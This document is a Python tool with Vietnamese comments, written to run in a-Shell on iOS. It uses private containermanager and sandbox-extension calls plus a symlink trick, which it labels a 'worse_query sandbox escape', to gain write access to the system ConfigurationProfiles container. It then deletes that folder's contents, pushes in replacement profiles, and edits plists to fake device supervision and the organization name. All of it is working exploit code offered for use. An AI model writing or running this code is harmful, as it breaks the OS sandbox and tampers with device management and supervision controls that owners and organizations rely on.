#!/usr/bin/env python3
"""
wq_push_cfg.py — Push local ConfigurationProfiles vào SystemGroup container
Chạy trên a-Shell:
  python3 wq_push_cfg.py

Source: ~/Documents/cfgprofiles/ConfigurationProfiles/
Target: /var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles/
"""
import ctypes
import ctypes.util
import os
import sys
import shutil
import plistlib
from ctypes import (c_void_p, c_char_p, c_int, c_int64, c_uint64,
                    c_size_t, POINTER, byref, cast)

APPGROUP_ID = "group.AsheKube.a-Shell"
SRC_DIR = os.path.expanduser("~/Documents/cfgprofiles/ConfigurationProfiles")
DST_DIR = "/var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles/Library/ConfigurationProfiles"

# ═══════════════════════════════════════════════════════════════
#  Load libs
# ═══════════════════════════════════════════════════════════════
libc = ctypes.CDLL(None)
mgr  = ctypes.CDLL("/usr/lib/system/libsystem_containermanager.dylib", ctypes.RTLD_LOCAL)
xpc  = ctypes.CDLL("/usr/lib/system/libxpc.dylib", ctypes.RTLD_LOCAL)
objc = ctypes.CDLL("/usr/lib/libobjc.A.dylib", ctypes.RTLD_LOCAL)
ctypes.CDLL("/System/Library/Frameworks/Foundation.framework/Foundation", ctypes.RTLD_LOCAL)

def sym(lib, name, restype, argtypes):
    try:
        fn = lib[name]
        fn.restype = restype
        fn.argtypes = argtypes
        return fn
    except (AttributeError, OSError):
        return None

qcreate   = sym(mgr, "container_query_create",              c_void_p, [])
qsetcls   = sym(mgr, "container_query_set_class",           None, [c_void_p, c_uint64])
qsetgids  = sym(mgr, "container_query_set_group_identifiers", None, [c_void_p, c_void_p])
qsetflags = sym(mgr, "container_query_operation_set_flags",  None, [c_void_p, c_uint64])
qsetpart  = sym(mgr, "container_query_operation_set_part",   None, [c_void_p, c_uint64])
qresult   = sym(mgr, "container_query_get_single_result",   c_void_p, [c_void_p])
qfree     = sym(mgr, "container_query_free",                None, [c_void_p])
copytoken = sym(mgr, "container_copy_sandbox_token",        c_void_p, [c_void_p])

sbconsume = sym(libc, "sandbox_extension_consume", c_int64, [c_char_p])
sbrelease = sym(libc, "sandbox_extension_release", c_int,   [c_int64])
free_fn   = sym(libc, "free",                      None,    [c_void_p])
xpcstr    = sym(xpc,  "xpc_string_create",         c_void_p, [c_char_p])
xpcrel    = sym(xpc,  "xpc_release",               None,     [c_void_p])

# ObjC
objc.objc_getClass.restype = c_void_p
objc.objc_getClass.argtypes = [c_char_p]
objc.sel_registerName.restype = c_void_p
objc.sel_registerName.argtypes = [c_char_p]

def sel(n): return objc.sel_registerName(n)
def cls(n): return objc.objc_getClass(n)
def msg(obj, selname, restype=c_void_p, argtypes=None, *args):
    objc.objc_msgSend.restype = restype
    objc.objc_msgSend.argtypes = [c_void_p, c_void_p] + (argtypes or [])
    return objc.objc_msgSend(obj, sel(selname), *args)

# iOS version
buf = ctypes.create_string_buffer(64)
bsize = c_size_t(64)
libc.sysctlbyname.restype = c_int
libc.sysctlbyname.argtypes = [c_char_p, c_void_p, POINTER(c_size_t), c_void_p, c_size_t]
libc.sysctlbyname(b"kern.osproductversion", buf, byref(bsize), None, 0)
ios_ver = buf.value.decode()
ios_major = int(ios_ver.split(".")[0])

def get_group_root():
    fm = msg(cls(b"NSFileManager"), b"defaultManager")
    ns = msg(cls(b"NSString"), b"stringWithUTF8String:", c_void_p, [c_char_p], APPGROUP_ID.encode())
    url = msg(fm, b"containerURLForSecurityApplicationGroupIdentifier:", c_void_p, [c_void_p], ns)
    if not url: return None
    path_ns = msg(url, b"path")
    if not path_ns: return None
    return msg(path_ns, b"UTF8String", c_char_p).decode()

def clean_symlink(group_root):
    caches = os.path.join(group_root, "Library", "Caches")
    try:
        if os.path.islink(caches) or os.path.exists(caches):
            if os.path.isdir(caches) and not os.path.islink(caches):
                shutil.rmtree(caches)
            else:
                os.remove(caches)
        os.makedirs(caches, exist_ok=True)
    except:
        pass

def escape(target):
    group_root = get_group_root()
    if not group_root: return -1
    caches = os.path.join(group_root, "Library", "Caches")

    required = [qcreate, qsetcls, qsetgids, qsetflags, qsetpart, qresult, copytoken, sbconsume]
    if any(fn is None for fn in required):
        return -2

    query = qcreate()
    if not query: return -3

    flags = 0x0000000800000000 if ios_major == 26 else 0x0000008000000000
    ident = xpcstr(APPGROUP_ID.encode())
    qsetcls(query, c_uint64(7))
    qsetgids(query, ident)
    qsetpart(query, c_uint64(3))
    qsetflags(query, c_uint64(flags))

    try:
        if os.path.islink(caches) or os.path.exists(caches):
            if os.path.isdir(caches) and not os.path.islink(caches):
                shutil.rmtree(caches)
            else:
                os.remove(caches)
        os.makedirs(os.path.dirname(caches), exist_ok=True)
        os.symlink(target, caches)
    except Exception as e:
        qfree(query) if qfree else None
        if xpcrel: xpcrel(ident)
        return -4

    result = qresult(query)
    if not result:
        qfree(query) if qfree else None
        if xpcrel: xpcrel(ident)
        clean_symlink(group_root)
        return -5

    token = copytoken(result)
    if not token:
        qfree(query) if qfree else None
        if xpcrel: xpcrel(ident)
        clean_symlink(group_root)
        return -6

    token_str = cast(token, c_char_p).value
    handle = sbconsume(token_str)

    if free_fn: free_fn(token)
    qfree(query) if qfree else None
    if xpcrel: xpcrel(ident)
    clean_symlink(group_root)
    return handle

def escape_release(h):
    if h is not None and h >= 0 and sbrelease:
        sbrelease(h)

# ═══════════════════════════════════════════════════════════════
#  Push files
# ═══════════════════════════════════════════════════════════════
def push_all():
    if not os.path.isdir(SRC_DIR):
        print(f"  [X] Source not found: {SRC_DIR}")
        print(f"  [!] Giải nén trước:")
        print(f'      python3 -c "import zipfile,os; zipfile.ZipFile(os.path.expanduser(\'~/Documents/ConfigurationProfiles.zip\')).extractall(os.path.expanduser(\'~/Documents/cfgprofiles\'))"')
        return

    # List files to push
    files = []
    for dirpath, dirnames, filenames in os.walk(SRC_DIR):
        for fn in filenames:
            src = os.path.join(dirpath, fn)
            rel = os.path.relpath(src, SRC_DIR)
            dst = os.path.join(DST_DIR, rel)
            sz = os.path.getsize(src)
            files.append((rel, src, dst, sz))

    print(f"  Source: {SRC_DIR}")
    print(f"  Target: {DST_DIR}")
    print(f"  Files:  {len(files)}")
    print()

    for rel, src, dst, sz in files:
        unit = f"{sz}B" if sz < 1024 else f"{sz/1024:.1f}K"
        print(f"    {rel:<50} {unit}")
    print()

    # Grant access giống Erosion: escape trực tiếp vào DST_DIR
    # worse_query(target) → symlink Caches→target → containermanagerd cấp extension
    # Sau khi consume token → process có quyền read/write vào target path
    print(f"  [*] Granting access → {DST_DIR}")
    h = escape(DST_DIR)
    if h is None or h < 0:
        print(f"  [X] Escape failed (ret={h})")
        print(f"      -2=missing symbols  -5=query rejected  -6=no token")
        return

    print(f"  [OK] Sandbox extension handle={h}")

    # Verify access (giống Erosion: isReadableFile + isWritableFile)
    readable = os.access(DST_DIR, os.R_OK)
    writable = os.access(DST_DIR, os.W_OK)
    print(f"  [{'OK' if readable else 'X'}] Readable: {readable}")
    print(f"  [{'OK' if writable else 'X'}] Writable: {writable}")

    if not writable:
        print(f"  [X] Không có quyền ghi dù đã consume token!")
        print(f"  [!] Thử escape vào parent...")
        escape_release(h)

        parent = os.path.dirname(DST_DIR)
        h = escape(parent)
        if h is None or h < 0:
            print(f"  [X] Parent escape cũng failed (ret={h})")
            return
        print(f"  [OK] Parent handle={h}")
        writable = os.access(DST_DIR, os.W_OK)
        print(f"  [{'OK' if writable else 'X'}] Writable after parent escape: {writable}")
        if not writable:
            print(f"  [X] Vẫn không ghi được — dừng lại")
            escape_release(h)
            return

    # Xoá NỘI DUNG bên trong ConfigurationProfiles (không xoá folder gốc)
    print(f"\n  [*] Xoá nội dung cũ trong: {DST_DIR}")
    del_ok = 0
    del_fail = 0
    try:
        for entry in os.listdir(DST_DIR):
            full = os.path.join(DST_DIR, entry)
            try:
                if os.path.isdir(full) and not os.path.islink(full):
                    shutil.rmtree(full)
                else:
                    os.remove(full)
                del_ok += 1
            except Exception as e:
                del_fail += 1
                print(f"  [X] Xoá {entry}: {e}")
    except Exception as e:
        print(f"  [X] listdir failed: {e}")

    print(f"  [OK] Xoá {del_ok} items, {del_fail} lỗi")

    # Copy toàn bộ files mới vào
    print(f"\n  [*] Copy {len(files)} files vào...\n")

    ok = 0
    fail = 0
    for rel, src, dst, sz in files:
        try:
            os.makedirs(os.path.dirname(dst), exist_ok=True)
            with open(src, "rb") as f:
                data = f.read()
            with open(dst, "wb") as f:
                f.write(data)
            ok += 1
            print(f"  [OK] {rel}")
        except Exception as e:
            fail += 1
            print(f"  [X]  {rel} — {e}")

    # Verify sau khi copy
    print(f"\n  [*] Verify...")
    try:
        entries = os.listdir(DST_DIR)
        print(f"  [OK] {len(entries)} items in target: {entries}")
    except Exception as e:
        print(f"  [X] Verify failed: {e}")

    escape_release(h)

    print(f"\n  {'='*50}")
    print(f"  Done: {ok} OK, {fail} failed")
    if ok > 0:
        print(f"  [!] Respring cần thiết để apply profiles")

# ═══════════════════════════════════════════════════════════════
#  Config tweaks (giống Erosion ConfigView)
# ═══════════════════════════════════════════════════════════════
CLOUD_CFG = os.path.join(DST_DIR, "CloudConfigurationDetails.plist")
SHARED_DEV = os.path.join(DST_DIR, "SharedDeviceConfiguration.plist")

def read_plist(path):
    try:
        with open(path, "rb") as f:
            return plistlib.load(f)
    except Exception as e:
        print(f"  [X] Read plist failed: {e}")
        return None

def write_plist(path, data):
    try:
        with open(path, "wb") as f:
            plistlib.dump(data, f, fmt=plistlib.FMT_BINARY)
        return True
    except Exception as e:
        print(f"  [X] Write plist failed: {e}")
        return False

def show_cloud_config():
    """Đọc và hiện CloudConfigurationDetails.plist"""
    print(f"\n  {'='*50}")
    print(f"  CloudConfigurationDetails.plist")
    print(f"  {'='*50}")

    h = escape(DST_DIR)
    if h is None or h < 0:
        print(f"  [X] Escape failed (ret={h})")
        return

    pl = read_plist(CLOUD_CFG)
    escape_release(h)

    if pl is None:
        print(f"  [X] Không đọc được file")
        return

    print()
    for k, v in sorted(pl.items()):
        vstr = str(v)
        if len(vstr) > 60:
            vstr = vstr[:60] + "..."
        print(f"    {k:<40} = {vstr}")

    print(f"\n  IsSupervised: {pl.get('IsSupervised', 'N/A')}")
    print(f"  OrganizationName: {pl.get('OrganizationName', 'N/A')}")
    return pl

def edit_supervision():
    """Đổi IsSupervised + OrganizationName trong CloudConfigurationDetails.plist"""
    print(f"\n  {'='*50}")
    print(f"  Edit Supervision")
    print(f"  {'='*50}")

    h = escape(DST_DIR)
    if h is None or h < 0:
        print(f"  [X] Escape failed (ret={h})")
        return

    pl = read_plist(CLOUD_CFG)
    if pl is None:
        # Tạo file mới nếu chưa có
        pl = {}

    current_sup = pl.get("IsSupervised", False)
    current_org = pl.get("OrganizationName", "")
    print(f"\n  Current:")
    print(f"    IsSupervised:    {current_sup}")
    print(f"    OrganizationName: {current_org}")

    # Toggle supervised
    print(f"\n  [1] Bật Supervision (IsSupervised = True)")
    print(f"  [2] Tắt Supervision (IsSupervised = False)")
    print(f"  [3] Đổi OrganizationName")
    print(f"  [4] Bật + đổi tên cùng lúc")
    print(f"  [0] Cancel")

    try:
        choice = input("\n  > ").strip()
    except (EOFError, KeyboardInterrupt):
        escape_release(h)
        return

    if choice == "0":
        escape_release(h)
        return

    if choice in ("1", "4"):
        pl["IsSupervised"] = True
        print(f"  [OK] IsSupervised = True")

    if choice == "2":
        pl["IsSupervised"] = False
        pl.pop("OrganizationName", None)
        print(f"  [OK] IsSupervised = False")
        print(f"  [OK] OrganizationName removed")

    if choice in ("3", "4"):
        try:
            name = input("  Tên tổ chức: ").strip()
        except (EOFError, KeyboardInterrupt):
            escape_release(h)
            return
        if name:
            pl["OrganizationName"] = name
            print(f"  [OK] OrganizationName = {name}")

    if write_plist(CLOUD_CFG, pl):
        print(f"\n  [OK] Đã ghi CloudConfigurationDetails.plist")
        # Verify
        pl2 = read_plist(CLOUD_CFG)
        if pl2:
            print(f"  [OK] Verify: IsSupervised={pl2.get('IsSupervised')}, Org={pl2.get('OrganizationName', 'N/A')}")
    else:
        print(f"  [X] Ghi thất bại")

    escape_release(h)

def edit_footnote():
    """Đổi LockScreenFootnote trong SharedDeviceConfiguration.plist"""
    print(f"\n  {'='*50}")
    print(f"  Edit Lock Screen Footnote")
    print(f"  {'='*50}")

    h = escape(DST_DIR)
    if h is None or h < 0:
        print(f"  [X] Escape failed (ret={h})")
        return

    pl = read_plist(SHARED_DEV)
    if pl is None:
        pl = {}

    current = pl.get("LockScreenFootnote", "")
    print(f"\n  Current footnote: \"{current}\"")

    try:
        text = input("  Footnote mới (enter để xoá): ").strip()
    except (EOFError, KeyboardInterrupt):
        escape_release(h)
        return

    pl["LockScreenFootnote"] = text

    if write_plist(SHARED_DEV, pl):
        print(f"  [OK] Footnote = \"{text}\"")
    else:
        print(f"  [X] Ghi thất bại")

    escape_release(h)

def show_all_plists():
    """Đọc tất cả plist trong ConfigurationProfiles"""
    print(f"\n  {'='*50}")
    print(f"  All plists in ConfigurationProfiles")
    print(f"  {'='*50}")

    h = escape(DST_DIR)
    if h is None or h < 0:
        print(f"  [X] Escape failed (ret={h})")
        return

    try:
        for entry in sorted(os.listdir(DST_DIR)):
            full = os.path.join(DST_DIR, entry)
            if os.path.isdir(full):
                print(f"\n  📁 {entry}/")
                try:
                    for sub in sorted(os.listdir(full)):
                        subfull = os.path.join(full, sub)
                        sz = os.path.getsize(subfull) if os.path.isfile(subfull) else 0
                        print(f"     📄 {sub} ({sz}B)")
                except:
                    pass
            elif entry.endswith(".plist"):
                sz = os.path.getsize(full)
                print(f"\n  📄 {entry} ({sz}B)")
                pl = read_plist(full)
                if pl:
                    for k, v in sorted(pl.items()):
                        vstr = str(v)
                        if len(vstr) > 50:
                            vstr = vstr[:50] + "..."
                        print(f"     {k:<35} = {vstr}")
            else:
                print(f"\n  📄 {entry}")
    except Exception as e:
        print(f"  [X] {e}")

    escape_release(h)

# ═══════════════════════════════════════════════════════════════
#  Menu
# ═══════════════════════════════════════════════════════════════
def menu():
    print("=" * 56)
    print("  ConfigurationProfiles Manager")
    print(f"  iOS {ios_ver} | worse_query sandbox escape")
    print("=" * 56)
    print(f"  Target: {DST_DIR}")

    syms = [qcreate, qsetcls, qsetgids, qsetflags, qsetpart, qresult, copytoken, sbconsume]
    ok_count = sum(1 for s in syms if s)
    print(f"  Symbols: {ok_count}/8")
    print()

    while True:
        print(f"  {'─'*50}")
        print(f"  [1] Xem CloudConfigurationDetails.plist")
        print(f"  [2] Edit Supervision (IsSupervised + OrgName)")
        print(f"  [3] Edit Lock Screen Footnote")
        print(f"  [4] Xem tất cả plists")
        print(f"  [5] Push folder config từ ~/Documents vào device")
        print(f"  [0] Exit")

        try:
            c = input("\n  > ").strip()
        except (EOFError, KeyboardInterrupt):
            break

        if c == "0": break
        elif c == "1": show_cloud_config()
        elif c == "2": edit_supervision()
        elif c == "3": edit_footnote()
        elif c == "4": show_all_plists()
        elif c == "5": push_all()

    print("\n  Done.")

# ═══════════════════════════════════════════════════════════════
if __name__ == "__main__":
    if "--push" in sys.argv:
        sys.argv.remove("--push")
        if len(sys.argv) > 1:
            SRC_DIR = sys.argv[1]
        push_all()
    else:
        menu()
